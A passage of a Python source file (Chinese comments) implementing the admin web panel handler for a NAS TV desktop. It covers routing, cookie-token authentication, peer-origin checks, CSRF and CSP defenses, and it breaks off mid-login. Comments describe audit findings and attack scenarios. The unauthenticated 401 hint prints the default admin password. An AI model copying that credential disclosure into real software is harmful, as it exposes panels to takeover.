# coding: utf-8
"""panel_routes: panel.py 按职责拆出的部分。

函数的全局名一律经 _P（由 panel.py 注入的本实例模块）解析，
这样单元测试用 importlib 多次加载 panel.py 时，各实例互不串台；
测试对 panel.<name> 的 monkeypatch 也仍然生效。
"""

import time
import os

__all__ = ['_ai_quota_load', '_ai_quota_save', 'ai_quota_take', 'Handler', '_native_path_allowed', 'native_cmd_ok', 'normalize_tv_app_entries', '_carry_voice', '_tv_apps_write', '_tv_conf_load', '_layout_key', '_layout_catalog', '_layout_home', '_layout_state', '_layout_auto_pos', '_layout_reset', '_layout_move', 'builtin_plugins_dir', 'ensure_builtin_plugins', 'plugin_sandbox_status', '_plugins_state', '_drop_plugin_from_conf', 'app_start_pkg', '_plugin_cli', '_report_dead_entries', 'sync_new_apps_into_conf', '_sync_new_apps_into_conf_unlocked', '_self_signed_cert', '_panel_tls_context', '_PanelHTTPServer', '_UnixHTTPServer', '_gateway_socket_path', '_serve_gateway_socket', 'cmd_serve', 'LOCAL_API_PREFIX', 'LOCAL_APP_PREFIX', 'LOCAL_VOICE_PREFIX', 'SECRET_PATHS', 'SECRET_POST_PATHS', 'APP_PKG_RE', 'MUST_CHANGE_PATHS']

# 与 fntv_contracts.api 的 P_REMOTE_* 一一对应；本模块 _P 引用数有架构门控
# 上限，_remote_gateway_ok 里不再新增 _P.C_API 取值。
_REMOTE_GATEWAY_PATHS = frozenset((
    "/api/remote/ping",
    "/api/remote/cmd",
    "/api/remote/voice",
))

_API_TITLES = {
    "/api/desktop": "开启/关闭桌面",
    "/api/autostart": "切换开机自启",
    "/api/config": "保存基础配置/NAS 账号",
    "/api/live-source": "保存并校验直播源",
    "/api/display": "切换显示模式",
    "/api/hw-drivers": "视频/音频驱动操作",
    "/api/install": "安装/修复流程",
    "/api/panel/change-password": "修改面板密码",
    "/api/remote/pair": "开启遥控配对窗口",
    "/api/remote/cmd": "处理手机遥控命令",
    "/api/remote/voice": "处理手机语音指令",
    "/api/remote/devices": "保存遥控设备/分组设置",
    "/api/mediatv/save": "保存影视TV播放设置",
    "/api/mediatv/logout": "退出影视TV登录",
    "/api/mediatv/login": "保存并登录影视TV",
    "/api/files/login": "保存并登录文件管理器",
    "/api/files/logout": "退出文件管理器登录",
    "/api/music/test": "测试音乐TV连接",
    "/api/music/save": "保存并登录音乐TV",
    "/api/music/settings": "保存音乐TV设置",
    "/api/music/cache-clear": "清除音乐TV缓存",
    "/api/music/restart": "重启音乐TV",
    "/api/audio/sink": "切换音频输出设备",
    "/api/ai/probe": "测试 AI 接口连接",
    "/api/tts/config": "保存回答语音音色",
    "/api/tts/test": "试听回答语音",
    "/api/ai/config": "保存 AI 设置",
    "/api/ai/chat": "AI 助手对话请求",
    "/api/ai/clear": "清空 AI 对话上下文",
    "/api/voice": "保存语音输入设置",
    "/api/voice-models/download": "下载语音模型",
    "/api/voice-models/verify": "校验语音模型",
    "/api/voice-models/cancel": "取消语音模型任务",
    "/api/voice-models/delete": "删除语音模型",
    "/api/voice-models/use": "切换语音识别引擎",
    "/api/voice-models/keep-warm": "切换语音模型常驻",
    "/api/app-start": "启动电视端应用",
    "/api/tv-apps": "保存电视桌面应用清单",
    "/api/tv-plugins": "操作桌面插件",
    "/api/tv-plugins/upload": "上传安装桌面插件",
    "/api/tv-layout": "调整首页应用位置",
    "/api/tv-voice": "登记/撤销应用语音能力",
    "/api/logout": "退出面板登录",
    "/login": "登录面板",
}


def _diag():
    """延迟取面板模块里的诊断日志模块（避免增加本模块的 _P 直接引用数）。"""
    return _P.diag


def _api_title(path):
    if path in _API_TITLES:
        return _API_TITLES[path]
    if path.startswith("/api/tv-plugins"):
        return "操作桌面插件"
    return "面板接口操作 %s" % path

def _ai_quota_load():
    try:
        with open(_P.AI_QUOTA_PATH, "r", encoding="utf-8") as fh:
            d = _P.json.load(fh)
        if isinstance(d, dict):
            _P._AI_DAY["day"] = str(d.get("day") or "")
            _P._AI_DAY["n"] = int(d.get("n") or 0)
    except (OSError, ValueError, TypeError):
        pass


def _ai_quota_save():
    P = _P
    try:
        P.os.makedirs(P.PKGVAR, exist_ok=True)
        tmp = P.AI_QUOTA_PATH + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            P.json.dump(P._AI_DAY, fh)
        P.os.replace(tmp, P.AI_QUOTA_PATH)
    except OSError:
        pass


def ai_quota_take():
    """记一次调用。返回 (ok, reason)。"""
    now = _P.time.time()
    day = _P.time.strftime("%Y-%m-%d", _P.time.localtime(now))
    with _P._AI_LOCK:
        _P._ai_quota_load()
        if _P._AI_DAY.get("day") != day:
            _P._AI_DAY["day"] = day
            _P._AI_DAY["n"] = 0
        _P._AI_HITS[:] = [t for t in _P._AI_HITS if now - t < 60]
        if len(_P._AI_HITS) >= _P.AI_MIN_LIMIT:
            return False, "问得太快了：每分钟最多 %d 次，稍等一下" % _P.AI_MIN_LIMIT
        if _P._AI_DAY["n"] >= _P.AI_DAY_LIMIT:
            return False, "今天的 AI 调用到了上限（%d 次）" % _P.AI_DAY_LIMIT
        _P._AI_HITS.append(now)
        _P._AI_DAY["n"] += 1
        _P._ai_quota_save()
        return True, ""


class Handler(_P.SystemRoutesMixin, _P.MediaRoutesMixin,
              _P.AiVoiceRoutesMixin, _P.TVRoutesMixin,
              _P.BaseHTTPRequestHandler):
    server_version = "fnos-desktop/dev"
    # 单个连接的读写超时：没有它，慢速连接可以永久占着 ThreadingHTTPServer 的线程。
    timeout = 30
    MAX_BODY = 64 * 1024

    @property
    def services(self):
        """当前请求使用的显式依赖包。

        production：由 server.services 注入；单测直接起 stdlib server 时退回
        composition root 的默认装配。测试也可用 `_panel_services` 显式注入 fake。
        """
        svc = getattr(self, "_panel_services", None)
        if svc is not None:
            return svc
        server = getattr(self, "server", None)
        svc = getattr(server, "services", None) if server is not None else None
        if svc is None:
            svc = _P.get_services()
        return svc

    def log_message(self, fmt, *args):
        pass

    # ---- 认证 ----
    # 审计 #8：Cookie 不再存密码本身。登录成功后签发随机 token
    # （secrets.token_urlsafe，进程内存保存），_auth_ok 只比对 token。
    # 密码泄露面收窄到「登录那一次 POST 请求体」，Cookie 即使被读走
    # 也换不到密码、改密码后旧 token 自动失效（TOKENS 以密码为域）。
    TOKEN_COOKIE = "fdpwd"

    def _password(self):
        # 返回配置里存的凭据域键：正常是 PBKDF2 哈希；老配置可能是明文/空。
        # 只作为 token 的分域键，不参与密码明文比较（比较走 AuthService）。
        return self.services.auth.password_domain()

    def _panel_user(self):
        return self.services.auth.panel_user()

    def _must_change_pwd(self):
        """是否处于「必须改密」状态（默认口令未换，或配置显式标了）。"""
        return self.services.auth.must_change_password()

    def _strip_prefix(self, path):
        """剥掉飞牛统一网关留下的 /app/<app> 前缀。

        trim_http_cgi 的 proxy_pass 不裁路径，网关把 /app/fnos-desktop/api/x
        原样送到 18620；本进程路由是按 "/api/x" 精确匹配的，不剥就全落空。
        局域网直连没有前缀，_pfx 为空，行为和以前完全一致。
        """
        pfx = _P._path_prefix()
        self._pfx = ""
        if pfx and (path == pfx or path.startswith(pfx + "/")):
            self._pfx = pfx
            rest = path[len(pfx):]
            return rest or "/"
        return path

    def _cookie(self):
        for part in (self.headers.get("Cookie") or "").split(";"):
            key, _, val = part.strip().partition("=")
            if key == self.TOKEN_COOKIE:
                return val
        return ""

    def _auth_hint(self):
        """401 的提示语：说清是「要登录」还是「要先改默认密码」。"""
        if self._must_change_pwd():
            return "请先登录并修改安装时的默认密码（默认账号 admin / 密码 123456789）"
        return "需要面板密码"

    def _peer_local(self):
        """请求来源是不是「真·本机这一跳」。

        审计 2026-12-09（F-02）：面板默认空密码（局域网免密是用户拍板的
        产品语义），但它又监听 0.0.0.0，还挂在统一网关后面。空密码 + 公网
        可达 = 任何人都是面板管理员，而面板能存原生应用命令。这里不改变
        「局域网免密」这件事本身，只把「公网」从这条语义里摘出去。
        unix socket 是统一网关：它确实在 NAS 后面，但那个 socket 是 0666，
        本机任何用户（包括低权限的普通账号）都能直连，前面并没有"已登录"
        这件事可依赖，而面板进程是 root。所以空密码时 unix/匿名对端不算
        本机，必须先在面板里设密码。

        审计 FNTV-01/FNTV-05（2026-12-10）：这里只回答「会不会是这台机器
        自己」，所以只认回环和网关那一跳；局域网来源交给 _peer_lan 判断，
        两者都不再含 link-local（169.254/16 只在没有 DHCP 的直连场景出现，
        不该被当成管理员，更不能当成云主机的元数据地址）。
        """
        host = self._peer_host()
        if host is None:
            return False
        if host == "loopback":
            return True
        return host == "gateway"

    def _peer_lan(self):
        """局域网私网来源（空密码时按产品语义仍然可用）。

        只认 RFC1918 / CGNAT 这类私网地址与回环；公网、link-local、以及
        分不清来源的匿名对端一律不算内网。
        """
        host = self._peer_host()
        if host is None:
            return False
        if host in ("loopback", "gateway"):
            return True
        try:
            ip = _P.ipaddress.ip_address(host)
        except ValueError:
            return False
        if ip.version == 6 and (ip.ipv4_mapped is not None):
            ip = ip.ipv4_mapped
        # ipaddress 的 is_private 把 169.254.0.0/16 也算进去了，而 link-local
        # 恰恰是"没配 DHCP 的直连"和云主机元数据服务的地址段（FNTV-05），
        # 必须单独排除，不能只看 is_private。
        if ip.is_link_local or ip.is_reserved or ip.is_unspecified:
            return False
        return bool(ip.is_private or ip.is_loopback)

    def _peer_host(self):
        """把 client_address 归一成 loopback / gateway / <ip> / None。"""
        try:
            peer = str((self.client_address or ("",))[0])
        except (IndexError, TypeError):
            return None
        if peer.startswith("unix:"):
            # 统一网关（trim_http_cgi，以 root 跑）经 app.sock 转发进来。socket
            # 已经是 0600 root-only（见 cmd_serve），能连上来的只有网关；而网关
            # 对 /app/fnos-desktop 是 is_admin_only，能走到这一步说明已经过了
            # fnOS 的管理员登录。
            #
            # 2.7.222：面板在 bwrap 用户命名空间里跑（uid_map 只映射包用户 947），
            # 命名空间外的 root 对端经 SO_PEERCRED 会显示为内核 overflowuid
            # 65534，而不是 0。socket 0600 仍只允许面板用户自己和 root 连入；
            # 面板自己（947）和普通用户（1000）都不会被当成网关。
            try:
                uid = int(peer.split(":")[1])
            except (IndexError, ValueError):
                return None
            return "gateway" if uid in (0, 65534) else None
        if peer in ("unix", "", "localhost"):
            return None
        if peer in ("127.0.0.1", "::1", "::ffff:127.0.0.1"):
            return "loopback"
        return peer

    def _auth_ok(self, query=None):
        # 2026-12-11：面板恒有密码（默认口令也要先登录），所以不再有
        # 「空密码 → 内网免密放行」的分支。凡是没带有效 Cookie 的请求，
        # 不管来自内网、公网还是网关，一律 401。
        want = self._password()
        # 审计 2026-11-24：只认 Cookie，不再接受 ?p=<token>。
        # 旧入口会让 token 出现在 URL/历史/Referer 里；panel 页面固定 "/"，
        # 没有任何必须走 query 的链路。
        return self.services.auth.authenticate_cookie(want, self._cookie())

    def _route_gate(self, method, path):
        """接口权限表的第一道闸（架构第 6 项）。

        只对 /api/ 与页面入口生效，静态资源照旧走后面的分支。判定：
          * 没登记 → 404（新增接口必须先在 fntv_contracts/api.py 登记）
          * public → 放行；其余类别交给后面的既有判定（登录/口令/管理员）
        这样「这个接口要什么权限」在表里一眼能看出来，不再散在 2500 行 if 里。
        """
        if not (path == "/" or path in ("/login", "/set-password")
                or path.startswith("/api/")):
            return True                      # 静态资源，不进权限表
        cls = _P.C_API.route_class(method, path)
        if cls is None:
            self._json({"ok": False, "error": "接口不存在"}, 404)
            return False
        return True

    # 本机回环直连放行 /api/ai/*：电视上说话问 AI 这条链路，AI 配置（接口
    # 地址、密钥）在面板进程（root）手里，TV 启动器跑在 mohui945 拿不到，
    # 也不该为了它给用户会话写专条 sudoers 提权。最省事的做法是让启动器
    # 直接问面板，由面板出去请求外部接口。
    #
    # 放行条件三条同时成立：对端是回环、Host 是回环、且没有任何
    # X-Forwarded-*。经反向代理/FN Connect 进来的请求一定带 X-Forwarded-*，
    # 不会因为「代理把 Host 改写成 127.0.0.1」而被误放行。
    def _local_api_ok(self, path):
        path = str(path or "")
        # 审计 2026-12-09（F-04）：改 /api/ai/config 是「写」——把 Base URL
        # 改成攻击者主机，下一次 chat 面板就会把已保存的 Bearer Key 带过去。
        # 这条必须管理员认证；电视端只读 status / 只发 chat，不需要它。
        if path.rstrip("/") == "/api/ai/config":
            return False
        # 同理：改回答语音的音色也得管理员认证，不然内网谁都能把电视声音换掉
        if path.rstrip("/") == "/api/tts/config":
            return False
        # 「哪些接口能用本机口令」不在代码里按前缀猜，由契约包的权限表声明：
        # 只有 session_or_local / local 这两类才走本机通道，没登记的一律不放行。
        method = getattr(self, "command", "GET")
        if not _P.C_API.local_allowed(method, path):
            return False
        for h in ("X-Forwarded-For", "X-Forwarded-Host",
                  "X-Forwarded-Uri", "X-Real-IP"):
            if self.headers.get(h):
                return False
        # 判定收在 local_auth.trusted_local() 一处（对端回环 + Host 回环 +
        # 无转发头 + 口令正确），别的服务调同一个函数。
        #
        # 2.7.83 起这里不再有任何「出错就放行」：local_auth 导入失败直接
        # 拒绝（面板启动时也会因此拒绝启动，见 serve 开头），口令刚生成也
        # 不放行（安装/升级脚本在启面板之前先跑 local_auth.py 生成口令）。
        if _P.local_auth is None:
            return False
        return _P.local_auth.trusted_local(self)

    def _remote_gateway_ok(self, path):
        """FN Connect 手机遥控：网关已经校验过 fnOS 会话（fnos-token）。

        手机 App 只拿得到 fnOS 登录 token，没有面板密码；而 /api/remote/*
        本来就只是转发给 tv_remote_agent。app.sock 是 0600（只有 root 的
        trim_http_cgi 能连），且网关对 /app/fnos-desktop 要求管理员登录，
        所以 unix:0 这一跳可以只对遥控接口免面板 Cookie，其它接口不放宽。
        """
        if self._peer_host() != "gateway":
            return False
        return path in _REMOTE_GATEWAY_PATHS

    def _secret_ok(self):
        """能不能碰「密钥 / root 动作」这一类接口（FNTV-01 2026-12-10）。

        2026-12-11 起面板恒有密码，「留空 = 局域网免密」那条语义没有了，
        所以这里等价于「已登录」。保留这个函数是为了把判定收在一处：
        以后若引入只读/低权限视图，改这里就够了。
        """
        return self._auth_ok()

    def _issue_token(self):
        """为当前密码签发（或复用）会话 token；密码改变则旧 token 失效。"""
        return self.services.auth.issue_token(self._password())

    def _send(self, code, body, ctype="application/json; charset=utf-8"):
        if isinstance(body, str):
            # 走飞牛统一网关（FN Connect）时面板挂在 /app/<app> 子路径下，
            # 页面里的 fetch('/api/...') 是绝对路径，会被浏览器打到站根。
            # 这里把前缀注入到页面最前面，劫持 fetch/XHR 补前缀。
            if "text/html" in ctype:
                # 前缀为空（局域网直连）时也要注入：页面里的 location.href 跳转
                # 统一走 _ftvP()，那个函数由这段脚本提供，不注入就会 ReferenceError。
                body = _P._inject_prefix(body, getattr(self, "_pfx", "") or "")
            body = body.encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("Referrer-Policy", "no-referrer")
            self.send_header("X-Content-Type-Options", "nosniff")
            # 审计 v2 F-19D：面板没有浏览器侧的第二道防线——任何 HTML 页面
            # （包括被网关代理出来的第三方页）都能把它嵌进 iframe 做点击劫持，
            # 页面里的 <base>/插件也完全不受限。这里只加「不改变现有页面行为」
            # 的那几条：禁 base 改写、禁插件、表单限同源。script-src 不动，
            # 面板本身就靠内联脚本，收紧会直接打不开。
            #
            # frame-ancestors 不再放开到「任意 http/https 源」（架构第 6 项）：
            # 那样等于任何站点都能把面板嵌进自己的页面做点击劫持。现在按请求
            # 的 Host 算出白名单：'self' + 同一台机器上的飞牛桌面/网关端口
            # （5666 桌面、5667 HTTPS、18620 自己）。别的源要嵌必须显式写
            # FNTV_FRAME_ANCESTORS（空格分隔），不再有隐式全开。
            self.send_header(
                "Content-Security-Policy",
                "frame-ancestors %s; base-uri 'none'; "
                "object-src 'none'; form-action 'self'"
                % _P._frame_ancestors(self.headers.get("Host") or ""))
            self.end_headers()
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            # 2 秒轮询 + 用户随手关页面：响应写到一半对端消失是常态，
            # 不能让它冒泡到 socketserver 把整段 traceback 刷进 panel.log。
            return

    def _redirect(self, location):
        pfx = getattr(self, "_pfx", "")
        if pfx and location.startswith("/") \
                and location != pfx and not location.startswith(pfx + "/"):
            location = pfx + location
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _json(self, obj, code=200):
        self._log_api_result(obj, code)
        self._send(code, _P.json.dumps(obj, ensure_ascii=False))

    def _diag_begin(self, method):
        self._diag_t0 = time.monotonic()
        self._diag_method = method
        self._diag_path = ""
        self._diag_req = ""
        self._diag_done = False

    def _log_api_result(self, obj, code):
        if getattr(self, "_diag_done", True):
            return
        method = getattr(self, "_diag_method", "")
        path = getattr(self, "_diag_path", "") or ""
        if not path or not (path.startswith("/api/") or path == "/login"):
            return
        ok = code < 400 and not (isinstance(obj, dict) and obj.get("ok") is False)
        # AI 状态轮询在后台测速期间会正常返回 ok=false，这是状态不是操作失败，
        # 不落诊断日志，避免每 2 秒轮询淹没真正的操作记录。
        if method == "GET" and code < 400 and path == "/api/ai/status":
            return
        if method != "POST" and ok:
            return
        self._diag_done = True
        err = ""
        if isinstance(obj, dict):
            err = str(obj.get("error") or obj.get("msg") or "")
        if not ok and not err:
            err = "HTTP %s" % code
        detail = ""
        if isinstance(obj, dict):
            try:
                detail = _diag().summarize_reply(obj)
            except Exception:
                detail = ""
        try:
            _diag().api(_api_title(path), method, path, code, ok,
                        duration_ms=(time.monotonic() - getattr(self, "_diag_t0", time.monotonic())) * 1000,
                        request=getattr(self, "_diag_req", ""), error=err,
                        detail=detail,
                        target=self.client_address[0] if self.client_address else "")
        except Exception:
            pass

    def _body(self):
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n < 0 or n > self.MAX_BODY:
                return {}
            raw = self.rfile.read(n) if n else b"{}"
            data = _P.json.loads(raw.decode("utf-8"))
            return data if isinstance(data, dict) else {}
        except (ValueError, OSError):
            return {}

    def _raw_body(self, limit):
        """读原始字节，不解析。语音是 WAV，_body() 按 JSON 解会直接返回 {}。"""
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n <= 0 or n > limit:
                return None
            return self.rfile.read(n)
        except (ValueError, OSError):
            return None

    def _form_body(self):
        """解析 application/x-www-form-urlencoded 请求体（登录表单用）。"""
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n < 0 or n > self.MAX_BODY:
                return {}
            raw = self.rfile.read(n) if n else b""
            data = _P.parse_qs(raw.decode("utf-8"), keep_blank_values=True)
            return {k: v[0] for k, v in data.items() if v}
        except (ValueError, OSError):
            return {}

    # ---- 路由 ----
    # ---- 路由 ----
    # 路由表把「路径 → 处理函数」显式列出；Handler 只负责鉴权、解析、
    # CSRF 与分发，具体业务处理按域拆在 panel_routes_{system,media,ai,tv}.py。
    GET_ROUTES = {
        "/api/remote/ping": "_get_remote_ping",
        "/api/remote/devices": "_get_remote_devices",
        "/api/display": "_get_display",
        "/api/status": "_get_status",
        "/api/config": "_get_config",
        "/api/installed-apps": "_get_installed_apps",
        "/api/live-source": "_get_live_source",
        "/api/entry-diag": "_get_entry_diag",
        "/api/login-diag": "_get_login_diag",
        "/api/diag-log": "_get_diag_log",
        "/api/hw-drivers": "_get_hw_drivers",
        "/api/mediatv": "_get_mediatv",
        "/api/files": "_get_files",
        "/api/music/state": "_get_music_state",
        "/api/ai/status": "_get_ai_status",
        "/api/tts/status": "_get_tts_status",
        "/api/voice": "_get_voice",
        "/api/voice-models": "_get_voice_models",
        "/api/voice-models/progress": "_get_voice_models_progress",
        "/api/tv-apps": "_get_tv_apps",
        "/api/tv-plugins": "_get_tv_plugins",
        "/api/tv-layout": "_get_tv_layout",
    }
    # 这两个接口收二进制 body，必须在 self._body() 之前分发（见各自处理函数）。
    POST_RAW_ROUTES = {
        "/api/remote/voice": "_post_remote_voice",
        "/api/tv-plugins/upload": "_post_tv_plugins_upload",
    }
    POST_ROUTES = {
        "/api/desktop": "_post_desktop",
        "/api/autostart": "_post_autostart",
        "/api/config": "_post_config",
        "/api/live-source": "_post_live_source",
        "/api/display": "_post_display",
        "/api/hw-drivers": "_post_hw_drivers",
        "/api/install": "_post_install",
        "/api/remote/pair": "_post_remote_pair",
        "/api/remote/cmd": "_post_remote_cmd",
        "/api/remote/devices": "_post_remote_devices",
        "/api/mediatv/save": "_post_mediatv_save",
        "/api/mediatv/logout": "_post_mediatv_logout",
        "/api/mediatv/login": "_post_mediatv_login",
        "/api/files/login": "_post_files_login",
        "/api/files/logout": "_post_files_logout",
        "/api/music/test": "_post_music",
        "/api/music/save": "_post_music",
        "/api/music/settings": "_post_music",
        "/api/music/cache-clear": "_post_music",
        "/api/music/restart": "_post_music",
        "/api/audio/sink": "_post_audio_sink",
        "/api/ai/probe": "_post_ai_probe",
        "/api/tts/config": "_post_tts_config",
        "/api/tts/test": "_post_tts_test",
        "/api/ai/config": "_post_ai_config",
        "/api/ai/chat": "_post_ai_chat",
        "/api/ai/clear": "_post_ai_clear",
        "/api/voice": "_post_voice",
        "/api/voice-models/download": "_post_voice_models_download",
        "/api/voice-models/verify": "_post_voice_models_verify",
        "/api/voice-models/cancel": "_post_voice_models_cancel",
        "/api/voice-models/delete": "_post_voice_models_delete",
        "/api/voice-models/use": "_post_voice_models_use",
        "/api/voice-models/keep-warm": "_post_voice_models_keep_warm",
        "/api/app-start": "_post_app_start",
        "/api/tv-apps": "_post_tv_apps",
        "/api/tv-plugins": "_post_tv_plugins",
        "/api/tv-layout": "_post_tv_layout",
        "/api/tv-voice": "_post_tv_voice",
        "/api/logout": "_post_logout",
    }

    def _dispatch(self, routes, path, query=None, data=None):
        name = routes.get(path)
        if name is None:
            self._json({"ok": False, "error": "not found"}, 404)
            return
        getattr(self, name)(path=path, query=query, data=data)

    def do_GET(self):
        self._diag_begin("GET")
        if _P.os.environ.get("FNOS_TV_REQ_LOG") == "1":
            # 诊断用：确认经 FN Connect / 手机 App 打开时到底带了什么 Host 和路径。
            # cookie 只记名字不记值，够判断网关用哪个会话 cookie 就行。
            cks = ",".join(sorted({
                c.split("=", 1)[0].strip()
                for c in (self.headers.get("Cookie") or "").split(";")
                if "=" in c})) or "-"
            _P.log("REQ %s host=%s xfh=%s xfp=%s ck=%s ref=%s ua=%s" % (
                self.path, self.headers.get("Host"),
                self.headers.get("X-Forwarded-Host"),
                self.headers.get("X-Forwarded-Prefix") or self.headers.get("X-Forwarded-Uri"),
                cks,
                (self.headers.get("Referer") or "")[:80],
                (self.headers.get("User-Agent") or "")[:60]))
        parsed = _P.urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        path = self._strip_prefix(path)
        self._diag_path = path
        query = _P.parse_qs(parsed.query)
        # 权限表在这里过第一道：/api/ 下的路径没登记就是 404，不再落到下面的
        # 路由表里碰运气（架构第 6 项：宁可 404，也不「默认放行」）。
        if not self._route_gate("GET", path):
            return

        if path == "/login":
            # 审计 #9：登录页本身只渲染表单；校验移到 do_POST（密码不再进
            # URL/历史/Referer）。GET /login?p=... 的旧入口不再承认密码。
            # 2026-12-11：面板恒有密码，不再有「没设密码就直接放行」的分支；
            # 已登录的人再打开登录页，按是否需改密分流。
            if self._auth_ok(query):
                self._redirect("/set-password" if self._must_change_pwd() else "/")
                return
            self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                       "text/html; charset=utf-8")
            return

        if path == "/set-password":
            # 强制改密页。没登录就先给登录页（页面本身不含任何业务数据）。
            if not self._auth_ok(query):
                self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                           "text/html; charset=utf-8")
                return
            self._send(200, _P._force_pwd_html(self._pfx), "text/html; charset=utf-8")
            return

        if (not self._auth_ok(query) and not self._local_api_ok(path)
                and not self._remote_gateway_ok(path)):
            if path == "/":
                self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                           "text/html; charset=utf-8")
                return
            self._json({"ok": False, "auth_required": True,
                        "error": self._auth_hint()}, 401)
            return

        # 「默认口令还没换」：除改密页/改密接口外一律关门。首页给强制改密页，
        # 其余接口回 403 + must_change_password，前端据此跳过去。
        # 本机回环那一小撮接口（电视语音问 AI / 起上游应用 / 登记语音能力）
        # 不挡：电视上没有键盘，挡了它们等于首装未改密时电视功能全废。
        if (self._must_change_pwd() and path not in _P.MUST_CHANGE_PATHS
                and not self._local_api_ok(path)):
            if path == "/":
                self._send(200, _P._force_pwd_html(self._pfx),
                           "text/html; charset=utf-8")
            else:
                self._json({"ok": False, "auth_required": True,
                            "must_change_password": True,
                            "error": "首次使用必须先修改默认密码"}, 403)
            return

        if path in _P.SECRET_PATHS and not self._secret_ok():
            self._json({"ok": False, "auth_required": True, "secret": True,
                        "error": "空密码时「改密钥 / 改上游 / 装包起应用」"
                                 "只允许在 NAS 本机操作，请先设置面板访问密码"},
                       403)
            return

        if path == "/":
            self._send(200, _P.PAGE, "text/html; charset=utf-8")
            return

        self._dispatch(self.GET_ROUTES, path, query=query)

    def do_POST(self):
        self._diag_begin("POST")
        parsed = _P.urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        path = self._strip_prefix(path)
        self._diag_path = path
        # 与 do_GET 同一道闸：没登记的接口直接 404（不回落到后面的路由表）
        if not self._route_gate("POST", path):
            return

        query = _P.parse_qs(parsed.query)

        # 审计补漏：CSRF。原先 POST 只要 body 是 JSON 就执行，既不查 Origin 也不
        # 看 Content-Type，于是任意网页用 text/plain 的「简单请求」就能驱动面板
        # （实测 Origin: http://evil.example → 200 + 动作入队）。两道闸：
        #   1) 带 Origin 且与 Host 不一致 → 403；
        #   2) POST /api/* 必须 application/json —— 跨站带这个头要预检，而这里不
        #      实现 CORS 预检，浏览器会自己把它们拦在外面。
        # /login 是表单（x-www-form-urlencoded），所以 Content-Type 只卡 /api/*。
        if _P._cross_site(self.headers.get("Origin"), self.headers.get("Host"),
                       self.headers.get("X-Forwarded-Host"),
                       self.client_address[0] if self.client_address else "",
                       self.headers.get("Sec-Fetch-Site"),
                       allow_opaque_origin=(path == "/login")):
            _P.log("拒绝跨站 POST %s：Origin=%r Host=%r XFH=%r Sec-Fetch-Site=%r remote=%r UA=%r" % (
                self.path, self.headers.get("Origin"), self.headers.get("Host"),
                self.headers.get("X-Forwarded-Host"),
                self.headers.get("Sec-Fetch-Site"),
                self.client_address[0] if self.client_address else "",
                (self.headers.get("User-Agent") or "")[:80]))
            self._json({"ok": False,
                        "error": "拒绝跨站请求：Origin 与 Host 不一致"}, 403)
            return
        if path.startswith("/api/"):
            ctype = (self.headers.get("Content-Type") or "")
            ctype = ctype.split(";")[0].strip().lower()
            # 语音是唯一收二进制的接口（WAV），别的 /api/* 一律 JSON。
            # 这道守卫是防 CSRF 的：audio/wav 不能用来发跨站表单，放行没风险。
            allow = {"application/json"}
            if path == "/api/remote/voice":
                allow.add("audio/wav")
                allow.add("application/octet-stream")
            # 插件包：application/zip 同样属于「浏览器不会让跨站表单发出」的类型，
            # 放行它不会打开 CSRF 口子（见上面那段审计注释）。
            if path == "/api/tv-plugins/upload":
                allow.add("application/zip")
                allow.add("application/octet-stream")
                allow.add("application/x-zip-compressed")
            if ctype not in allow:
                self._json({"ok": False, "error":
                            "POST /api/* 必须使用 Content-Type: application/json"
                            "（当前为 %r）" % (ctype or "空")}, 415)
                return

        # 审计 #9：登录走 POST 表单，密码只在请求体里，不进 URL。
        if path == "/login":
            self._post_login()
            return

        if (not self._auth_ok(query) and not self._local_api_ok(path)
                and not self._remote_gateway_ok(path)):
            self._json({"ok": False, "auth_required": True,
                        "error": self._auth_hint()}, 401)
            return

        # 改密接口：默认口令状态下唯一可写的接口，所以放在 must_change 闸前面。
        if path == "/api/panel/change-password":
            self._post_change_password(self._body())
            return

        # 默认口令未换：除改密外一律关门（不可绕过）。本机回环的电视接口同样
        # 放行，理由见 GET 那一处。
        if (self._must_change_pwd() and path not in _P.MUST_CHANGE_PATHS
                and not self._local_api_ok(path)):
            self._json({"ok": False, "auth_required": True,
                        "must_change_password": True,
                        "error": "首次使用必须先修改默认密码"}, 403)
            return

        if (path in _P.SECRET_PATHS or path in _P.SECRET_POST_PATHS) \
                and not self._secret_ok():
            self._json({"ok": False, "auth_required": True, "secret": True,
                        "error": "空密码时「改密钥 / 改上游 / 装包起应用 / "
                                 "装插件」只允许在 NAS 本机操作，"
                                 "请先设置面板访问密码"},
                       403)
            return

        # 二进制接口必须在 self._body() 之前分发，否则请求体会被按 JSON 读掉。
        if path in self.POST_RAW_ROUTES:
            try:
                self._diag_req = "content_type=%s size=%s" % (
                    (self.headers.get("Content-Type") or "").split(";")[0],
                    self.headers.get("Content-Length") or 0)
            except Exception:
                pass
            self._dispatch(self.POST_RAW_ROUTES, path, query=query)
            return

        data = self._body()
        try:
            self._diag_req = _diag().summarize_payload(data)
        except Exception:
            self._diag_req = ""
        self._dispatch(self.POST_ROUTES, path, query=query, data=data)

    def _post_login(self):
        ip = self.client_address[0]
        if _P._login_locked(ip):
            self._json({"ok": False,
                        "error": "密码错误次数过多，请 1 分钟后再试"}, 429)
            return
        form = self._form_body()
        supplied = form.get("p", "")
        supplied_u = (form.get("u") or "").strip() or self.services.auth.default_user()
        want = self._password()
        # 账号 + 密码都对才发 token。账号只是登录标识（不做权限分级），
        # 但仍然要校验——否则登录页上的「账号」就是摆设。
        if self.services.auth.authenticate_credentials(
                supplied_u, supplied, password_domain=want):
            _P._login_note(ip, True)
            _diag().event("登录面板", "成功", component="auth", target=ip,
                          command="POST /login", detail="账号=%s 下一步=%s"
                          % (supplied_u, "/set-password" if self._must_change_pwd() else "/"))
            self._diag_done = True
            tok = self._issue_token()
            # 默认口令没换：直接送到强制改密页，不进主界面。
            target = "/set-password" if self._must_change_pwd() else "/"
            self.send_response(302)
            self.send_header("Set-Cookie",
